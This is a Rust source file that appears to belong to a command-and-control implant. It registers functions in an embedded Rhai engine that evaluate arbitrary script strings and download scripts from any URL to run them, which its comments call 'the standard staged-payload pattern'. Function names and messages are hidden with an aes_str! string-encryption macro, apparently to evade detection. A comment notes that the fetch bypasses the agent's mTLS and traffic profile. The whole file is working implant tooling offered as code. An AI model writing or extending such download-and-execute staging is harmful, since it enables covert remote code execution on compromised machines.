// src/agent/scripting/loader.rs
//
// Allows a running Rhai script to download and execute another script,
// or to evaluate an arbitrary Rhai string - the standard staged-payload pattern.
//
// Each call creates a fresh ExtensionManager so the child script has the full
// API surface but its own scope. State written with internal_state_set is shared
// (same Arc) if the parent passed it through; otherwise it's isolated.

use rhai::Engine;
use crate::strcrypt_rt;
use strcrypt::aes_str;

pub fn register(engine: &mut Engine) {

    // Evaluate a Rhai script string in a fresh engine and return its output.
    // runs through the dep host layer - "// requires:
    // dep:<id>" pragmas are fetched before eval, and a DEP_MISSING:<id>
    // result is retried once after a transparent fetch.
    engine.register_fn(&aes_str!("internal_exec_script"), |script: &str| -> String {
        let mut em = super::ExtensionManager::new();
        super::deps_host::run_with_deps(script, vec![], move |s, a| em.run_script(s, a))
    });

    // Download a Rhai script from a URL and execute it.
    // Accepts any HTTP/HTTPS URL. NOTE: this uses a bare reqwest client -
    // the agent's mTLS certs, proxy config, and traffic profile do NOT
    // apply to this fetch.
    engine.register_fn(&aes_str!("internal_load_script"), |url: &str| -> String {
        let script = match reqwest::blocking::get(url) {
            Ok(r)  => match r.text() {
                Ok(t)  => t,
                Err(e) => return format!("{}{}", aes_str!("Error reading response: "), e),
            },
            Err(e) => return format!("{}{}: {}", aes_str!("Error fetching "), url, e),
        };
        let mut em = super::ExtensionManager::new();
        super::deps_host::run_with_deps(&script, vec![], move |s, a| em.run_script(s, a))
    });

    // Download and execute a script, passing additional args to it.
    // args_json: JSON array of strings that become the `args` variable in the script.
    engine.register_fn(&aes_str!("internal_load_script_args"), |url: &str, args_json: &str| -> String {
        let script = match reqwest::blocking::get(url) {
            Ok(r)  => r.text().unwrap_or_default(),
            Err(e) => return format!("{}{}", aes_str!("Error: "), e),
        };
        let args: Vec<String> = serde_json::from_str(args_json).unwrap_or_default();
        let mut em = super::ExtensionManager::new();
        super::deps_host::run_with_deps(&script, args, move |s, a| em.run_script(s, a))
    });
}